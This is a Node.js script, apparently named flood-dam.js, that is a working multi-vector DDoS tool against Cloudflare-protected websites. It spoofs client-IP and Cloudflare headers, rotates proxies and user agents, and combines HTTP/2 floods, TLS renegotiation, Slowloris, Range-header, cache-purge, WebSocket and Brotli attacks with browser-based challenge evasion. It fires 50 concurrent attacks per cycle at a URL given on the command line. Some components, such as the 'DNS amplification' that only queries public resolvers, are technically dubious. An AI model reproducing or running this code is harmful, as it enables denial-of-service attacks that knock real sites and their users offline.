const puppeteer = require('puppeteer');
const axios = require('axios');
const fs = require('fs');
const crypto = require('crypto');
const http = require('http');
const https = require('https');
const net = require('net');
const tls = require('tls');

const proxyList = fs.readFileSync('proxy.txt', 'utf-8').split('\n').filter(Boolean);
const userAgentList = fs.readFileSync('ua.txt', 'utf-8').split('\n').filter(Boolean);

// ============= CLOUDFLARE BYPASS & DDoS ENHANCEMENT =============

const cloudflareBypassHeaders = {
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
    'Accept-Language': 'en-US,en;q=0.5',
    'Accept-Encoding': 'gzip, deflate, br',
    'Connection': 'keep-alive',
    'Upgrade-Insecure-Requests': '1',
    'Sec-Fetch-Dest': 'document',
    'Sec-Fetch-Mode': 'navigate',
    'Sec-Fetch-Site': 'none',
    'Sec-Fetch-User': '?1',
    'Cache-Control': 'max-age=0',
    'TE': 'Trailers'
};

const getRandomIP = () => {
    return `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
};

const getRandomPort = () => {
    return Math.floor(Math.random() * 65535) + 1024;
};

// Method 1: HTTP/2 Flood with Pseudo-Header Spoofing
const http2Flood = async (url, proxy, userAgent) => {
    try {
        const parsedUrl = new URL(url);
        const options = {
            hostname: parsedUrl.hostname,
            port: parsedUrl.port || 443,
            path: parsedUrl.pathname + parsedUrl.search,
            method: 'GET',
            headers: {
                ...cloudflareBypassHeaders,
                'User-Agent': userAgent,
                'X-Forwarded-For': getRandomIP(),
                'CF-Connecting-IP': getRandomIP(),
                'True-Client-IP': getRandomIP(),
                'X-Real-IP': getRandomIP(),
                'X-Original-URL': parsedUrl.pathname,
                'X-Rewrite-URL': parsedUrl.pathname,
                'CF-Ray': crypto.randomBytes(16).toString('hex'),
                'CF-Worker': crypto.randomBytes(8).toString('hex'),
                'CDN-Loop': 'cloudflare',
                'CF-Request-ID': crypto.randomBytes(32).toString('hex')
            },
            rejectUnauthorized: false,
            timeout: 3000
        };

        const req = https.request(options, (res) => {
            res.destroy();
        });
        
        req.on('error', () => {});
        req.end();
    } catch (err) {}
};

// Method 2: TLS Re-negotiation Attack (CPU exhaustion)
const tlsRenegotiationAttack = async (host, port = 443) => {
    try {
        const socket = tls.connect({
            host: host,
            port: port,
            rejectUnauthorized: false,
            secureProtocol: 'TLSv1_2_method',
            ciphers: 'ALL:!aNULL:!eNULL:!LOW:!MEDIUM:!EXP:!RC4:!SEED'
        }, () => {
            for (let i = 0; i < 100; i++) {
                socket.renegotiate({}, (err) => {});
            }
        });
        
        setTimeout(() => socket.destroy(), 5000);
    } catch (err) {}
};

// Method 3: Slowloris variant for Cloudflare
const slowlorisCloudflare = async (host, port = 80) => {
    const socket = net.createConnection(port, host);
    
    const headers = [
        `GET /${crypto.randomBytes(16).toString('hex')} HTTP/1.1`,
        `Host: ${host}`,
        'User-Agent: ' + userAgentList[Math.floor(Math.random() * userAgentList.length)],
        'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language: en-US,en;q=0.5',
        'Accept-Encoding: gzip, deflate',
        'Connection: keep-alive',
        'X-Forwarded-For: ' + getRandomIP(),
        'X-Request-ID: ' + crypto.randomBytes(32).toString('hex')
    ];
    
    socket.on('connect', () => {
        socket.write(headers.join('\r\n') + '\r\n\r\n');
        
        // Keep connection alive with partial headers
        const interval = setInterval(() => {
            socket.write('X-Random: ' + crypto.randomBytes(16).toString('hex') + '\r\n');
        }, 10000);
        
        socket.on('close', () => clearInterval(interval));
    });
    
    setTimeout(() => socket.destroy(), 30000);
};

// Method 4: Range Header Attack
const rangeHeaderAttack = async (url, proxy, userAgent) => {
    try {
        const ranges = [
            'bytes=0-0, -1',
            'bytes=0-0, 0-0, -1',
            'bytes=0-0, 0-0, 0-0, -1',
            'bytes=0-1000000, 1000000-2000000',
            'bytes=0-0, -1, -2, -3',
            'bytes=0-0, 0-0, 0-0, 0-0, -1'
        ];
        
        const range = ranges[Math.floor(Math.random() * ranges.length)];
        
        await axios.get(url, {
            headers: {
                ...cloudflareBypassHeaders,
                'User-Agent': userAgent,
                'Range': range,
                'If-Range': crypto.randomBytes(16).toString('hex'),
                'X-Forwarded-For': getRandomIP()
            },
            proxy: proxy ? { host: proxy.split(':')[0], port: proxy.split(':')[1] } : null,
            timeout: 5000,
            maxRedirects: 0
        });
    } catch (err) {}
};

// Method 5: Cache Poisoning via Purging
const cachePurgeFlood = async (url, proxy, userAgent) => {
    try {
        const parsedUrl = new URL(url);
        const purgeMethods = [
            'PURGE',
            'PURGEFROM',
            'X-PURGE',
            'FASTPURGE',
            'BAN',
            'HTTP-PURGE'
        ];
        
        const method = purgeMethods[Math.floor(Math.random() * purgeMethods.length)];
        
        const options = {
            hostname: parsedUrl.hostname,
            port: parsedUrl.port || 443,
            path: parsedUrl.pathname,
            method: method,
            headers: {
                'User-Agent': userAgent,
                'X-Forwarded-For': getRandomIP(),
                'X-Purge-Method': 'all',
                'X-Cache-Tags': '*'
            }
        };
        
        const req = https.request(options);
        req.on('error', () => {});
        req.end();
    } catch (err) {}
};

// Method 6: WebSocket Flood (if available)
const websocketFlood = async (url, proxy) => {
    try {
        const wsUrl = url.replace('http://', 'ws://').replace('https://', 'wss://');
        const WebSocket = require('ws');
        
        const ws = new WebSocket(wsUrl, {
            headers: {
                'User-Agent': userAgentList[Math.floor(Math.random() * userAgentList.length)],
                'X-Forwarded-For': getRandomIP()
            },
            timeout: 5000
        });
        
        ws.on('open', () => {
            for (let i = 0; i < 1000; i++) {
                ws.send(crypto.randomBytes(1024).toString('hex'));
            }
            setTimeout(() => ws.close(), 1000);
        });
    } catch (err) {}
};

// Method 7: DNS Amplification via HTTP
const dnsAmplification = async (targetHost) => {
    try {
        const dnsPayloads = [
            `https://dns.google/resolve?name=${targetHost}&type=A&random_padding=${crypto.randomBytes(64).toString('hex')}`,
            `https://cloudflare-dns.com/dns-query?name=${targetHost}&type=A&ct=application/dns-message`,
            `https://1.1.1.1/dns-query?name=${targetHost}&type=AAAA`
        ];
        
        for (const payload of dnsPayloads) {
            axios.get(payload, { timeout: 3000 }).catch(() => {});
        }
    } catch (err) {}
};

// Method 8: Brotli Bomb (compression bomb)
const brotliBomb = async (url, proxy, userAgent) => {
    try {
        // Request with brotli compression preference
        await axios.get(url, {
            headers: {
                ...cloudflareBypassHeaders,
                'User-Agent': userAgent,
                'Accept-Encoding': 'br',
                'X-Forwarded-For': getRandomIP()
            },
            proxy: proxy ? { host: proxy.split(':')[0], port: proxy.split(':')[1] } : null,
            decompress: false,
            timeout: 3000
        });
    } catch (err) {}
};

// ============= MAIN FLOOD FUNCTIONS =============

const sendHttpRequest = async (url, proxy, userAgent) => {
    try {
        await axios.get(url, {
            headers: { 
                'User-Agent': userAgent,
                'X-Forwarded-For': getRandomIP(),
                'CF-Connecting-IP': getRandomIP(),
                'True-Client-IP': getRandomIP()
            },
            proxy: proxy ? { host: proxy.split(':')[0], port: proxy.split(':')[1] } : null,
            timeout: 3000,
            httpAgent: new http.Agent({ keepAlive: true, maxSockets: 100 }),
            httpsAgent: new https.Agent({ keepAlive: true, maxSockets: 100, rejectUnauthorized: false })
        });
    } catch (err) {}
};

const bypassCloudflare = async (url, proxy, userAgent) => {
    const browser = await puppeteer.launch({ 
        headless: true,
        args: ['--no-sandbox', '--disable-setuid-sandbox', '--disable-dev-shm-usage']
    });
    const page = await browser.newPage();

    await page.setUserAgent(userAgent);
    await page.setViewport({ width: 1280, height: 800 });
    await page.setExtraHTTPHeaders({ 
        'Accept-Language': 'en-US,en;q=0.9',
        'X-Forwarded-For': getRandomIP()
    });

    try {
        await page.goto(url, { waitUntil: 'domcontentloaded', timeout: 15000 });
        await page.waitForTimeout(3000);
        
        // Execute JavaScript to bypass challenges
        await page.evaluate(() => {
            document.cookie = "__cf_bm=" + Math.random().toString(36) + "; path=/;";
        });
    } catch (err) {}

    await browser.close();
};

// ============= ENHANCED MULTI-THREADED ATTACK =============

const sendRequest = async (url, timeLimit) => {
    const endTime = Date.now() + timeLimit * 1000;
    const parsedUrl = new URL(url);
    const host = parsedUrl.hostname;

    // Launch multiple attack vectors simultaneously
    const attackFunctions = [
        () => sendHttpRequest(url, proxyList[Math.floor(Math.random() * proxyList.length)], userAgentList[Math.floor(Math.random() * userAgentList.length)]),
        () => http2Flood(url, proxyList[Math.floor(Math.random() * proxyList.length)], userAgentList[Math.floor(Math.random() * userAgentList.length)]),
        () => rangeHeaderAttack(url, proxyList[Math.floor(Math.random() * proxyList.length)], userAgentList[Math.floor(Math.random() * userAgentList.length)]),
        () => cachePurgeFlood(url, proxyList[Math.floor(Math.random() * proxyList.length)], userAgentList[Math.floor(Math.random() * userAgentList.length)]),
        () => slowlorisCloudflare(host, 443),
        () => tlsRenegotiationAttack(host),
        () => dnsAmplification(host),
        () => brotliBomb(url, proxyList[Math.floor(Math.random() * proxyList.length)], userAgentList[Math.floor(Math.random() * userAgentList.length)])
    ];

    while (Date.now() < endTime) {
        // Run all attack methods concurrently
        const promises = [];
        for (let i = 0; i < 50; i++) { // 50 concurrent attacks per cycle
            const attackFunc = attackFunctions[Math.floor(Math.random() * attackFunctions.length)];
            promises.push(attackFunc());
        }
        await Promise.allSettled(promises);
        
        // Also run browser-based bypass occasionally
        if (Math.random() > 0.9) {
            bypassCloudflare(url, proxyList[Math.floor(Math.random() * proxyList.length)], userAgentList[Math.floor(Math.random() * userAgentList.length)]);
        }
    }
};

// ============= MAIN =============
const [url, time] = process.argv.slice(2);
const timeLimit = parseInt(time);

if (!url || !timeLimit) {
    console.log('Usage: node flood-dam.js <url> <time>');
    console.log('Example: node flood-dam.js https://target.com 60');
    process.exit(1);
}

console.log('🔥 CLOUDFLARE DDoS ATTACK STARTED 🔥');
console.log(`Target: ${url}`);
console.log(`Duration: ${timeLimit} seconds`);
console.log('Attack vectors: HTTP/2 Flood, TLS Renegotiation, Slowloris, Range Attack, Cache Purge, WebSocket, DNS Amp, Brotli Bomb\n');

sendRequest(url, timeLimit);